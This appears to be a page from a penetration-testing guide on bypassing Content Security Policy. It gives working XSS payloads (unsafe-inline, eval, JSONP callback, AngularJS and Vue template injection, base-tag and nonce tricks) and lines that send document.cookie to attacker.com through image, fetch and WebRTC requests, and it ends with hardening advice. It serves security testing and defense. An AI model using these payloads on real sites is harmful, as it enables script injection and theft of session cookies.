# Content Security Policy (CSP) Bypass

> **OWASP Mapping:** WSTG-CLNT-13 — Testing Content Security Policy
> **OWASP Top 10:** A05:2021 — Security Misconfiguration
> **CWE:** CWE-942
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

Content Security Policy is a browser-enforced security mechanism delivered via HTTP header or `<meta>` tag that restricts which resources a page can load and execute. CSP is the primary defense-in-depth control against XSS exploitation — even when an XSS vulnerability exists, a strict CSP can prevent the attacker from executing arbitrary JavaScript. However, CSP policies are frequently misconfigured, leaving gaps that allow XSS payloads to bypass the intended restrictions.

Understanding CSP bypass techniques is essential for web application penetration testing because CSP is increasingly deployed as the primary XSS mitigation. An XSS finding without a CSP bypass is significantly less impactful than one with a demonstrated bypass. The complexity of CSP directives means that even security-conscious organizations often deploy policies with subtle weaknesses.

## Technical Deep-Dive

### CSP Directive Overview

Key directives:

| Directive | Controls | Example |
|---|---|---|
| `default-src` | Fallback for all resource types | `default-src 'self'` |
| `script-src` | JavaScript execution | `script-src 'self' cdn.example.com` |
| `style-src` | CSS stylesheets | `style-src 'self' 'unsafe-inline'` |
| `img-src` | Image loading | `img-src * data:` |
| `connect-src` | XHR, fetch, WebSocket | `connect-src 'self' api.example.com` |
| `font-src` | Font loading | `font-src fonts.googleapis.com` |
| `frame-src` | iframe sources | `frame-src 'self'` |
| `frame-ancestors` | Who can frame this page | `frame-ancestors 'none'` |
| `base-uri` | Base URL restrictions | `base-uri 'self'` |
| `form-action` | Form submission targets | `form-action 'self'` |
| `object-src` | Plugin objects | `object-src 'none'` |
| `report-uri` / `report-to` | Violation reporting | `report-uri /csp-report` |

Source values:

| Value | Meaning |
|---|---|
| `'self'` | Same origin |
| `'none'` | Block all |
| `'unsafe-inline'` | Allow inline scripts/styles |
| `'unsafe-eval'` | Allow eval(), setTimeout(string), etc. |
| `'nonce-abc123'` | Allow elements with matching nonce |
| `'sha256-...'` | Allow scripts matching the hash |
| `'strict-dynamic'` | Trust scripts loaded by already-trusted scripts |
| `data:` | Allow data: URIs |
| `blob:` | Allow blob: URIs |
| `*.example.com` | Wildcard subdomain |

### Evaluating CSP Strength

#### Google CSP Evaluator

Use https://csp-evaluator.withgoogle.com/ to analyze a CSP policy. It identifies:

- Unsafe directives (`unsafe-inline`, `unsafe-eval`)
- Missing directives (no `object-src`, no `base-uri`)
- Bypassable domain allowlists (known JSONP/Angular CDNs)
- Nonce/hash issues

#### Manual Assessment Checklist

```
[ ] Is script-src present? (if not, falls back to default-src)
[ ] Does it include 'unsafe-inline'?
[ ] Does it include 'unsafe-eval'?
[ ] Does it whitelist CDNs with JSONP endpoints?
[ ] Does it whitelist domains hosting Angular/Vue?
[ ] Is 'strict-dynamic' used? (bypasses domain allowlists)
[ ] Are nonces properly randomized per request?
[ ] Is object-src restricted? (Flash/Java plugin execution)
[ ] Is base-uri restricted? (base tag injection)
[ ] Is the CSP in a meta tag? (frame-ancestors ignored)
[ ] Is there a report-only policy? (not enforced)
```

### unsafe-inline Exploitation

When `script-src` includes `'unsafe-inline'`:

```
Content-Security-Policy: script-src 'self' 'unsafe-inline'
```

All inline JavaScript execution is permitted:

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
<div onmouseover=alert(document.domain)>
```

`unsafe-inline` effectively negates CSP's XSS protection. This is the simplest bypass.

### unsafe-eval Exploitation

When `script-src` includes `'unsafe-eval'`:

```
Content-Security-Policy: script-src 'self' 'unsafe-eval'
```

Dynamic code execution is permitted:

```javascript
eval('alert(document.domain)')
setTimeout('alert(document.domain)', 0)
setInterval('alert(document.domain)', 0)
new Function('alert(document.domain)')()

// Template literal exploitation
var fn = new Function('return alert(document.domain)');
fn();
```

If `unsafe-inline` is blocked but `unsafe-eval` is allowed, and you have an injection point in existing JavaScript:

```javascript
// If you can inject into a string that's later eval'd
var userInput = "'; alert(document.domain); //'";
eval("var x = '" + userInput + "'");
```

### JSONP Callback Gadgets

If the CSP allows a domain that hosts JSONP endpoints, you can execute arbitrary JavaScript:

```
Content-Security-Policy: script-src 'self' https://accounts.google.com
```

JSONP endpoint:

```
https://accounts.google.com/o/oauth2/revoke?callback=alert(1)
```

Exploit:

```html
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(document.domain)//"></script>
```

Common domains with JSONP endpoints:

| Domain | JSONP Endpoint |
|---|---|
| `accounts.google.com` | `/o/oauth2/revoke?callback=` |
| `www.google.com` | `/complete/search?client=chrome&callback=` |
| `cdnjs.cloudflare.com` | Various library files |
| `cdn.jsdelivr.net` | Various library files |
| `raw.githubusercontent.com` | Host arbitrary JS |
| `*.amazonaws.com` | S3-hosted JSONP |

The CSP Evaluator tool identifies allowlisted domains known to host JSONP endpoints.

### Angular/Vue CSP Bypass via Template Injection

#### Angular (CSP-compatible mode)

If Angular JS (1.x) is loaded from an allowed domain:

```
Content-Security-Policy: script-src 'self' https://cdnjs.cloudflare.com
```

```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.3/angular.min.js"></script>
<div ng-app ng-csp>
  {{constructor.constructor('alert(document.domain)')()}}
</div>
```

Angular expressions bypass CSP because Angular's template engine evaluates expressions without using `eval()` (when in CSP-compatible mode with `ng-csp`).

Version-specific payloads:

```html
<!-- Angular 1.0.1-1.1.5 -->
{{constructor.constructor('alert(1)')()}}

<!-- Angular 1.2.0-1.2.18 -->
{{'a]'.constructor.prototype.charAt=[].join;$eval('x]alert(1)')}}

<!-- Angular 1.4.0+ with Sandbox Escape -->
{{'a]'.constructor.prototype.charAt=[].join;$eval('x=alert(1)')}}

<!-- Angular 1.6.0+ (sandbox removed) -->
{{constructor.constructor('alert(document.domain)')()}}
```

#### Vue.js

Vue template injection with CSP bypass:

```html
<!-- If Vue is loaded from an allowed source -->
<div id="app">{{_c.constructor('alert(document.domain)')()}}</div>
```

### Base Tag Injection

If `base-uri` is not restricted in the CSP:

```
Content-Security-Policy: script-src 'nonce-abc123'
```

Inject a `<base>` tag to change the base URL for relative script paths:

```html
<base href="https://attacker.com/">
<!-- Now all relative script paths load from attacker.com -->
<!-- If the page has: <script nonce="abc123" src="/js/app.js"></script> -->
<!-- It now loads: https://attacker.com/js/app.js -->
```

This only works if:

1. `base-uri` is not set in the CSP
2. The page loads scripts using relative URLs
3. You can inject HTML before the script tags

### Nonce and Hash Issues

#### Nonce Reuse

If the nonce is static or predictable:

```
Content-Security-Policy: script-src 'nonce-static123'
```

```html
<script nonce="static123">alert(document.domain)</script>
```

Check if the nonce changes on every page load. If it is static, cached, or derived from predictable values (timestamp, session ID), it can be predicted.

#### Nonce Leakage

Nonces might be leaked via:

- CSS injection: `<style>script[nonce^="a"]{background:url(https://attacker.com/leak?n=a)}</style>` — character-by-character exfiltration
- DOM access: If XSS allows reading `document.querySelector('script[nonce]').nonce`
- Source code leakage: Nonce visible in cached responses

#### Hash-Based CSP

```
Content-Security-Policy: script-src 'sha256-abc...'
```

If the hash matches an existing inline script, and the attacker can inject content that changes the script's meaning (e.g., via DOM clobbering affecting the script's behavior), the hash still validates.

### CSP via Meta Tag Limitations

```html
<meta http-equiv="Content-Security-Policy" content="script-src 'self'">
```

Limitations of meta tag CSP:

- `frame-ancestors` is ignored (only works in HTTP header)
- `report-uri` is ignored
- `sandbox` is ignored
- The meta tag must appear before any script or resource loading
- If attacker can inject HTML before the meta tag, CSP is bypassed

### Policy Injection via Header Injection

If the application has an HTTP header injection vulnerability:

```
GET /page?lang=en%0d%0aContent-Security-Policy:%20script-src%20'unsafe-inline' HTTP/1.1
```

This injects a second CSP header. When multiple CSP headers exist, browsers enforce all of them — the most restrictive policy wins for each directive. However, if the injected policy is more permissive for a specific directive not covered by the original, it may create a gap.

More practically, injecting `Content-Security-Policy-Report-Only` instead:

```
Content-Security-Policy-Report-Only: script-src 'unsafe-inline'
```

Report-Only does not enforce restrictions — but it cannot relax an existing enforced policy.

### Exfiltration via Allowed Destinations

Even with strict `script-src`, data can be exfiltrated through other allowed channels:

```javascript
// img-src * — Image request exfiltration
new Image().src = 'https://attacker.com/exfil?data=' + document.cookie;

// connect-src * — Fetch-based exfiltration
fetch('https://attacker.com/exfil', {method: 'POST', body: document.cookie, mode: 'no-cors'});

// WebRTC — may bypass connect-src restrictions
var pc = new RTCPeerConnection({iceServers: [{urls: 'stun:attacker.com'}]});
pc.createDataChannel('');
pc.createOffer().then(o => pc.setLocalDescription(o));
```

```html
<!-- DNS prefetch — works even with strict connect-src in some browsers -->
<link rel="dns-prefetch" href="//data.attacker.com">

<!-- CSS-based exfiltration (no JS needed, requires style-src 'unsafe-inline') -->
<style>
input[name="csrf"][value^="a"] { background: url(https://attacker.com/?v=a); }
input[name="csrf"][value^="b"] { background: url(https://attacker.com/?v=b); }
</style>
```

### strict-dynamic Bypass

```
Content-Security-Policy: script-src 'strict-dynamic' 'nonce-abc123'
```

`strict-dynamic` means: any script loaded by an already-trusted script is also trusted. Domain allowlists are ignored.

If you find a way to make a trusted script load attacker-controlled code:

```javascript
// If a trusted script does:
var s = document.createElement('script');
s.src = userControlledUrl; // DOM XSS in trusted script
document.body.appendChild(s);
// The loaded script is trusted due to strict-dynamic
```

### Burp Suite CSP Analysis

1. **Response Inspection**: Check CSP headers in Proxy > HTTP history responses
2. **Scanner**: Burp flags weak CSP configurations (unsafe-inline, unsafe-eval, overly permissive domains)
3. **Hackvertor**: Use Burp's Hackvertor extension for encoding payloads to bypass CSP-adjacent WAF rules
4. **Logger++**: Filter responses by CSP header presence to map which pages have CSP and which do not

### Tools

- **CSP Evaluator (Google)**: https://csp-evaluator.withgoogle.com/ — Analyzes policy strength
- **csp-bypass.com**: Searchable database of CSP bypass techniques by allowed domain
- **CSPRecon**: Identifies domains in CSP that host bypassable content
- **Burp Suite**: Built-in CSP analysis in scanner findings

## Detection & Mitigation Awareness

Strong CSP configuration:

```
Content-Security-Policy:
  default-src 'none';
  script-src 'strict-dynamic' 'nonce-{random}';
  style-src 'self';
  img-src 'self';
  connect-src 'self';
  font-src 'self';
  object-src 'none';
  base-uri 'none';
  form-action 'self';
  frame-ancestors 'none';
  report-uri /csp-report
```

Common weaknesses that make CSP bypassable:

| Weakness | Bypass |
|---|---|
| `unsafe-inline` | Direct inline XSS |
| `unsafe-eval` | eval-based execution |
| CDN in allowlist | JSONP or library gadgets |
| Missing `base-uri` | Base tag injection |
| Missing `object-src` | Plugin-based execution |
| Static nonce | Nonce prediction |
| `data:` in script-src | `<script src="data:text/javascript,alert(1)">` |
| `blob:` in script-src | Blob URL script creation |

## Cross-References

- [Reflected XSS](xss-reflected.md) — CSP as defense against reflected XSS
- [Stored XSS](xss-stored.md) — CSP as defense against stored XSS
- [Filter Circumvention](../13-waf-and-filter-evasion/filter-circumvention.md) — WAF bypass techniques complementing CSP bypass
- [Clickjacking](clickjacking.md) — frame-ancestors directive

## References

- OWASP Testing Guide: Testing Content Security Policy (WSTG-CLNT-13)
- PortSwigger Web Security Academy: CSP Bypass
- CWE-942: Permissive Cross-domain Policy with Untrusted Domains
- Google CSP Evaluator: https://csp-evaluator.withgoogle.com/
- Content Security Policy Level 3 (W3C)
- "CSP Is Dead, Long Live CSP" — Google Research Paper
- PortSwigger: "Bypassing CSP with Policy Injection"
